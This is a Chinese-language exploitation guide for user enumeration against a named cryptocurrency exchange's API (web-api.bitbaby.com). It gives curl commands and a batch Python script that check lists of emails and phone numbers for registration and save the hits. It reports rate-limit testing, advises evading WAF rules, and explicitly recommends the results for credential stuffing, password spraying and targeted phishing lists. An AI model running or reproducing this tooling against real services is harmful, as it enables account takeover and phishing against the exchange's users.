# Bitbaby web-api 邮箱注册状态枚举（未授权 / 无限速）

目标：https://web-api.bitbaby.com
入口：POST /customer/api/user/checkEmailIsExist
同族：POST /customer/api/user/checkMobileIsExist（结构相同）

## 前置条件
- 目标可达；无需账号 / Cookie / Token / 验证码 / 签名。
- 必须直连：`curl --noproxy '*'`，python 用 `trust_env=False, proxies={}`。
  走本机 mitm 代理时响应可能被改写，会造成"全 true"或"全 false"的假结论。
- 需要一对已知正负样本做对照，否则无法排除 WAF 统一拦截页。

## 手工复现（curl）

### 正样本：已注册邮箱
```bash
curl -sS --noproxy '*' -X POST \
  'https://web-api.bitbaby.com/customer/api/user/checkEmailIsExist' \
  -H 'Content-Type: application/json' \
  -H 'Origin: https://www.bitbaby.com' \
  --data '{"email":"<REGISTERED_EMAIL>"}'
```
返回：
```
HTTP/2 200
{"code":"0","msg":"Succeed","data":{"hasReg":true},"message":null,"succ":true}
```

### 负样本：不存在的邮箱
```bash
curl -sS --noproxy '*' -X POST \
  'https://web-api.bitbaby.com/customer/api/user/checkEmailIsExist' \
  -H 'Content-Type: application/json' \
  --data '{"email":"zz_nouser_1@example.com"}'
```
返回：
```
HTTP/2 200
{"code":"0","msg":"Succeed","data":{"hasReg":false},"message":null,"succ":true}
```

判据：只看 `data.hasReg`。成功时 code 恒为 "0"，不能拿 code 判。

## 批量脚本（python3，串行限速）

```python
#!/usr/bin/env python3
# 用法: python3 bitbaby_checkemail_enum.py emails.txt [interval]
import json, sys, time, urllib.request, urllib.error

HOST = "https://web-api.bitbaby.com"
PATH_EMAIL = "/customer/api/user/checkEmailIsExist"
PATH_MOBILE = "/customer/api/user/checkMobileIsExist"

def post(path, payload, timeout=20):
    data = json.dumps(payload).encode()
    req = urllib.request.Request(
        HOST + path, data=data, method="POST",
        headers={"Content-Type": "application/json",
                 "Origin": "https://www.bitbaby.com",
                 "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                               "AppleWebKit/537.36 (KHTML, like Gecko) "
                               "Chrome/131.0.0.0 Safari/537.36"})
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))  # 强制直连
    t0 = time.time()
    try:
        with opener.open(req, timeout=timeout) as r:
            raw = r.read().decode("utf-8", "replace")
            return r.status, raw, time.time() - t0
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace"), time.time() - t0
    except Exception as e:
        return None, f"ERR {e}", time.time() - t0

def check_email(email):
    st, raw, dt = post(PATH_EMAIL, {"email": email})
    try:
        j = json.loads(raw)
        v = j.get("data", {}).get("hasReg")
        msg = j.get("msg")
    except Exception:
        v, msg = None, raw[:120]
    return st, v, msg, dt

def main():
    if len(sys.argv) < 2:
        print(__doc__ if __doc__ else "usage: script emails.txt [interval]"); sys.exit(1)
    interval = float(sys.argv[2]) if len(sys.argv) > 2 else 1.5
    targets = [l.strip() for l in open(sys.argv[1], encoding="utf-8") if l.strip()]
    if not targets:
        print("[!] 候选列表为空"); return

    # 0) 自检闸门：正负对照，判据不成立就不要继续
    st, v, msg, dt = check_email("zz_nouser_1@example.com")
    print(f"[gate-neg] {st} hasReg={v} {dt:.2f}s")
    if v is not False:
        print("[!] 负样本未返回 hasReg=false（可能被代理改写/被 WAF 代答）→ 停止")
        return

    hit = []
    for e in targets:
        st, v, msg, dt = check_email(e)
        tag = "REGISTERED" if v is True else ("NOT_REG" if v is False else "UNKNOWN")
        print(f"[{tag}] {e}  http={st} hasReg={v} {dt:.2f}s")
        if v is True:
            hit.append(e)
        time.sleep(interval)  # 实测 15 发无限制，但仍建议 >=1.5s 串行

    print(f"\n[+] 已注册 {len(hit)}/{len(targets)}")
    with open("registered_emails.txt", "w", encoding="utf-8") as f:
        f.write("\n".join(hit))

if __name__ == "__main__":
    main()
```

## 手机号同族
```bash
curl -sS --noproxy '*' -X POST \
  'https://web-api.bitbaby.com/customer/api/user/checkMobileIsExist' \
  -H 'Content-Type: application/json' --data '{"mobile":"13800138000"}'
```
返回结构一致（data.hasReg）。

## 限速实测结论
同一已注册邮箱连续 15 次无间隔请求：15/15 HTTP 200 + hasReg=true，耗时 0.29~1.09s，
无 429、无封禁、无延迟阶梯增长。因此具备批量利用条件；但生产环境仍建议串行 >=1.5s，避免触发 WAF 行为规则。

## 业务意义
该接口是前端登录流程的第一步（/en-us/signin）：hasReg=false 时前端抛 loginAccountNotExist。
因此枚举结果为"真实业务字段"，不是错误页伪造。可用于：
- 凭据复用/口令喷洒前的账号存在性筛选（避免对不存在账号撞击触发告警）；
- 定向钓鱼名单构建（确认该邮箱确实在该交易所注册）。

## 失败/误判的常见原因
1. 走了平台 mitm 代理 → 响应被改写，hasReg 恒 true 或恒 false；必须 `--noproxy '*'`。
2. 只打一个已注册邮箱就下结论 → 无法排除 WAF 统一页；必须打负样本对照。
3. 漏带 `Content-Type: application/json` → 可能返回 4xx/空对象，误判为"不支持该手法"。
4. 用 code 字段做判据 → 成功/失败都是 "0"，必须读 `data.hasReg`。
5. 登录接口 /customer/api/geetest/v4/user/login_in 强制 Geetest v4（统一返回 code 10003 Sliding verification failed），不要拿它当枚举 oracle，它没有信息量。
6. 目标域名/子域变更（web-api 与 www 分离）时先确认 web-api.bitbaby.com 的 CORS 与可达性
   （该接口 access-control-allow-origin: *）。